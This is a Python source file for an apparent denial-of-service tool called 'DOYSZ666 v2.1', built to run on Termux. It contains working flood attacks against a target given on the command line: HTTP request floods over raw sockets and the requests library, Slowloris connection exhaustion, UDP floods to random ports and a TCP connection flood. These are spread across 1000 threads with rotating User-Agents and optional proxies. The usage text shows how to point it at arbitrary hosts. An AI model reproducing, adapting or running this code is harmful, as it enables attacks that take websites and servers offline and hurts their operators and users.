#!/usr/bin/env python3
"""
DOYSZ666 v2.1 - TERMUX COMPATIBLE
FIXED BY KILLER_VOIDS - NO MISSING MODULES
"""

import socket
import threading
import random
import time
import sys
import json
import os
from concurrent.futures import ThreadPoolExecutor, as_completed

# Try import with fallbacks
try:
    import requests
    REQUESTS_AVAILABLE = True
except ImportError:
    print("[-] requests module not installed, HTTP flood disabled")
    REQUESTS_AVAILABLE = False

try:
    from fake_useragent import UserAgent
    UA_AVAILABLE = True
except ImportError:
    print("[-] fake_useragent not installed, using default User-Agent")
    UA_AVAILABLE = False

try:
    import dns.resolver
    DNS_AVAILABLE = True
except ImportError:
    print("[-] dnspython not installed, recon limited")
    DNS_AVAILABLE = False

# =================== CONFIG ===================
MAX_THREADS = 1000
PROXY_TIMEOUT = 3
USE_PROXY = False  # Set True if you have proxy list
# ==============================================

class DOYSZ666_v21:
    def __init__(self, target, port=80, mode="hybrid"):
        self.target = target
        self.port = port
        self.mode = mode
        self.is_attacking = False
        self.user_agents = []
        self.proxies = []
        self.target_urls = []
        
        self._init_user_agents()
        self._init_target_urls()
        
        if USE_PROXY:
            self._load_proxies()
    
    def _init_user_agents(self):
        """Initialize User-Agent list"""
        if UA_AVAILABLE:
            try:
                ua = UserAgent()
                # Generate 100 random UAs
                self.user_agents = [ua.random for _ in range(100)]
            except:
                self.user_agents = []
        
        # Fallback UAs if module not available
        if not self.user_agents:
            self.user_agents = [
                'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36',
                'Mozilla/5.0 (Linux; Android 10) AppleWebKit/537.36',
                'Mozilla/5.0 (iPhone; CPU iPhone OS 14_0 like Mac OS X) AppleWebKit/605.1.15',
                'Mozilla/5.0 (X11; Linux x86_64; rv:88.0) Gecko/20100101 Firefox/88.0',
                'Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/537.36'
            ]
    
    def _init_target_urls(self):
        """Initialize target URLs"""
        base_urls = [
            f"http://{self.target}/",
            f"https://{self.target}/",
            f"http://{self.target}:{self.port}/",
            f"https://{self.target}:{self.port}/"
        ]
        
        # Common paths for Layer 7 attack
        common_paths = [
            '', '/', '/api', '/api/v1', '/api/v2', '/graphql',
            '/wp-admin', '/wp-login.php', '/admin', '/login',
            '/search', '/products', '/users', '/news', '/blog',
            '/api/users', '/api/posts', '/api/comments',
            '/api/auth/login', '/api/auth/register',
            '/rest/api', '/jsonrpc', '/xmlrpc.php'
        ]
        
        # Generate all combinations
        for base in base_urls:
            for path in common_paths:
                self.target_urls.append(base.rstrip('/') + path)
        
        # Add some with query parameters
        for _ in range(20):
            url = random.choice(self.target_urls)
            if '?' not in url:
                self.target_urls.append(url + f"?id={random.randint(1, 10000)}")
    
    def _load_proxies(self):
        """Load proxies from file or generate"""
        proxy_file = "proxies.txt"
        if os.path.exists(proxy_file):
            with open(proxy_file, 'r') as f:
                self.proxies = [line.strip() for line in f if line.strip()]
        else:
            # Some public proxy servers (may not work, just example)
            self.proxies = [
                "103.156.141.11:8080",
                "45.77.56.114:3128", 
                "138.197.102.119:80",
                "209.97.150.167:3128"
            ]
    
    def _get_random_ua(self):
        """Get random User-Agent"""
        return random.choice(self.user_agents) if self.user_agents else "Mozilla/5.0"
    
    def _raw_socket_http_flood(self):
        """HTTP flood using raw sockets (no requests module needed)"""
        while self.is_attacking:
            try:
                # Create socket
                s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
                s.settimeout(3)
                s.connect((self.target, self.port))
                
                # Build HTTP request
                method = random.choice(['GET', 'POST', 'PUT'])
                path = random.choice(['/', '/api', '/search', '/users'])
                
                headers = [
                    f"{method} {path} HTTP/1.1",
                    f"Host: {self.target}",
                    f"User-Agent: {self._get_random_ua()}",
                    "Accept: text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8",
                    "Accept-Language: en-US,en;q=0.5",
                    "Accept-Encoding: gzip, deflate",
                    "Connection: keep-alive",
                    "Upgrade-Insecure-Requests: 1",
                ]
                
                if method == 'POST':
                    fake_data = f"data={random.randint(100000, 999999)}"
                    headers.append(f"Content-Type: application/x-www-form-urlencoded")
                    headers.append(f"Content-Length: {len(fake_data)}")
                    request = '\r\n'.join(headers) + '\r\n\r\n' + fake_data
                else:
                    request = '\r\n'.join(headers) + '\r\n\r\n'
                
                # Send request
                s.send(request.encode())
                
                # Try to read response (but ignore it)
                try:
                    s.recv(1024)
                except:
                    pass
                
                s.close()
                
            except socket.error:
                pass
            except Exception:
                pass
    
    def _requests_http_flood(self):
        """HTTP flood using requests module (if available)"""
        if not REQUESTS_AVAILABLE:
            return
        
        while self.is_attacking:
            try:
                url = random.choice(self.target_urls)
                headers = {'User-Agent': self._get_random_ua()}
                
                if random.choice([True, False]):
                    # GET request
                    response = requests.get(
                        url, 
                        headers=headers, 
                        timeout=PROXY_TIMEOUT,
                        verify=False,
                        params={'q': random.randint(1, 1000000)}
                    )
                else:
                    # POST request
                    response = requests.post(
                        url,
                        headers=headers,
                        timeout=PROXY_TIMEOUT,
                        verify=False,
                        data={'data': ''.join(random.choices('abcdefghijklmnopqrstuvwxyz', k=50))}
                    )
                
                print(f"[+] HTTP: {url[:50]} - Status: {response.status_code}")
                
            except requests.exceptions.RequestException:
                pass
            except Exception:
                pass
    
    def _slowloris_attack(self):
        """Slowloris attack - maintain many open connections"""
        sockets_list = []
        
        while self.is_attacking:
            try:
                # Create new socket
                s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
                s.settimeout(10)
                s.connect((self.target, self.port))
                
                # Send partial headers
                s.send(f"GET / HTTP/1.1\r\n".encode())
                s.send(f"Host: {self.target}\r\n".encode())
                s.send(f"User-Agent: {self._get_random_ua()}\r\n".encode())
                s.send("Accept: text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8\r\n".encode())
                
                # Keep connection alive
                sockets_list.append(s)
                
                # Maintain existing sockets
                for sock in sockets_list[:]:
                    try:
                        if random.random() > 0.3:  # 70% chance to send keep-alive
                            sock.send(f"X-{random.randint(1000, 9999)}: {random.randint(1, 9999)}\r\n".encode())
                    except:
                        sockets_list.remove(sock)
                
                # Limit sockets to prevent memory issues
                if len(sockets_list) > 500:
                    for _ in range(100):
                        if sockets_list:
                            sock = sockets_list.pop()
                            try:
                                sock.close()
                            except:
                                pass
                
                time.sleep(random.uniform(10, 30))
                
            except socket.error:
                pass
        
        # Cleanup
        for sock in sockets_list:
            try:
                sock.close()
            except:
                pass
    
    def _udp_flood(self):
        """Traditional UDP flood"""
        while self.is_attacking:
            try:
                sock = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
                
                # Generate random payload
                payload_size = random.randint(1024, 65500)
                payload = random._urandom(payload_size)
                
                # Send to random ports
                for _ in range(random.randint(1, 10)):
                    target_port = random.randint(1, 65535)
                    sock.sendto(payload, (self.target, target_port))
                
                sock.close()
                
            except socket.error:
                pass
    
    def _tcp_syn_flood(self):
        """TCP SYN flood (raw socket needed)"""
        while self.is_attacking:
            try:
                # Create raw socket (may require root)
                s = socket.socket(socket.AF_INET, socket.SOCK_RAW, socket.IPPROTO_TCP)
                
                # Build fake IP header (simplified)
                source_ip = f"{random.randint(1,255)}.{random.randint(1,255)}.{random.randint(1,255)}.{random.randint(1,255)}"
                
                # This is simplified - real SYN flood needs proper packet crafting
                # For now, fallback to normal TCP connection flood
                s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
                s.settimeout(1)
                s.connect((self.target, self.port))
                s.close()
                
            except:
                pass
    
    def attack(self):
        """Main attack dispatcher"""
        if self.mode == "http":
            if REQUESTS_AVAILABLE and random.random() > 0.5:
                self._requests_http_flood()
            else:
                self._raw_socket_http_flood()
                
        elif self.mode == "slowloris":
            self._slowloris_attack()
            
        elif self.mode == "udp":
            self._udp_flood()
            
        elif self.mode == "tcp":
            self._tcp_syn_flood()
            
        else:  # hybrid
            attacks = [
                self._raw_socket_http_flood,
                self._udp_flood,
                self._slowloris_attack,
            ]
            random.choice(attacks)()
    
    def start(self):
        """Start the attack"""
        self.is_attacking = True
        
        print(f"""
[DOYSZ666 v2.1] ATTACK STARTED
Target: {self.target}:{self.port}
Mode: {self.mode}
Threads: {MAX_THREADS}
Duration: Infinite (Ctrl+C to stop)
User Agents: {len(self.user_agents)}
Target URLs: {len(self.target_urls)}
        """)
        
        # Start attack threads
        with ThreadPoolExecutor(max_workers=MAX_THREADS) as executor:
            futures = []
            
            for i in range(MAX_THREADS):
                future = executor.submit(self.attack)
                futures.append(future)
            
            try:
                # Monitor attack
                start_time = time.time()
                request_count = 0
                
                while self.is_attacking:
                    elapsed = time.time() - start_time
                    
                    # Print stats every 10 seconds
                    if int(elapsed) % 10 == 0:
                        print(f"[+] Attack running: {int(elapsed)}s | Threads active: {threading.active_count()}")
                    
                    time.sleep(1)
                    
            except KeyboardInterrupt:
                print("\n[!] Keyboard interrupt detected")
                self.stop()
            
            # Wait for threads
            for future in as_completed(futures):
                try:
                    future.result(timeout=1)
                except:
                    pass
    
    def stop(self):
        """Stop attack"""
        self.is_attacking = False
        print("[DOYSZ666] Attack stopped")

def banner():
    print(r"""
    ╔═╗┌─┐┬ ┬┌─┐┌─┐  ╦ ╦┌─┐┌─┐┬┌─  ┌┐ ┌─┐┌─┐┬┌─
    ║  ├─┤└┬┘├─┘├┤   ║║║├┤ ├─┤├┴┐  ├┴┐├┤ ├┤ ├┴┐
    ╚═╝┴ ┴ ┴ ┴  └─┘  ╚╩╝└─┘┴ ┴┴ ┴  └─┘└─┘└─┘┴ ┴
    ╔╦╗┌─┐┌─┐┬  ┌─┐  ╔╦╗┬ ┬┌─┐  ╦ ╦┌─┐┬┌┬┐
     ║║├┤ │ ││  ├┤    ║ │││├┤   ║║║├─┤│ │ 
    ═╩╝└─┘└─┘┴─┘└─┘   ╩ └┴┘└─┘  ╚╩╝┴ ┴┴ ┴ 
    """)
    print("\n" + "="*60)
    print("DOYSZ666 v2.1 - TERMUX EDITION".center(60))
    print("FIXED BY KILLER_VOIDS".center(60))
    print("="*60 + "\n")

def show_help():
    print("""
Usage: python doysz666_v21.py <target> [port] [mode] [threads]

Arguments:
  target  : IP address or domain name
  port    : Port number (default: 80)
  mode    : hybrid, http, slowloris, udp, tcp (default: hybrid)
  threads : Number of threads (default: 1000)

Examples:
  python doysz666_v21.py example.com
  python doysz666_v21.py 192.168.1.1 443 http 500
  python doysz666_v21.py target.com 80 slowloris 200
    """)

def check_dependencies():
    """Check and install missing dependencies"""
    missing = []
    
    if not REQUESTS_AVAILABLE:
        missing.append("requests")
    
    if not UA_AVAILABLE:
        missing.append("fake-useragent")
    
    if missing:
        print(f"[-] Missing modules: {', '.join(missing)}")
        print("[+] Try installing with: pip3 install " + " ".join(missing))
        print("[+] Or continue with limited functionality")
        return False
    
    return True

if __name__ == "__main__":
    banner()
    
    if len(sys.argv) < 2:
        show_help()
        sys.exit(1)
    
    target = sys.argv[1]
    port = int(sys.argv[2]) if len(sys.argv) > 2 else 80
    mode = sys.argv[3] if len(sys.argv) > 3 else "hybrid"
    threads = int(sys.argv[4]) if len(sys.argv) > 4 else MAX_THREADS
    
    # Update config
    MAX_THREADS = threads
    
    # Check if we have minimal dependencies
    check_dependencies()
    
    print(f"[+] Target: {target}:{port}")
    print(f"[+] Mode: {mode}")
    print(f"[+] Threads: {threads}")
    print("[+] Starting in 5 seconds...")
    time.sleep(5)
    
    tool = DOYSZ666_v21(target, port, mode)
    
    try:
        tool.start()
    except KeyboardInterrupt:
        tool.stop()
    except Exception as e:
        print(f"[-] Error: {e}")
        sys.exit(1)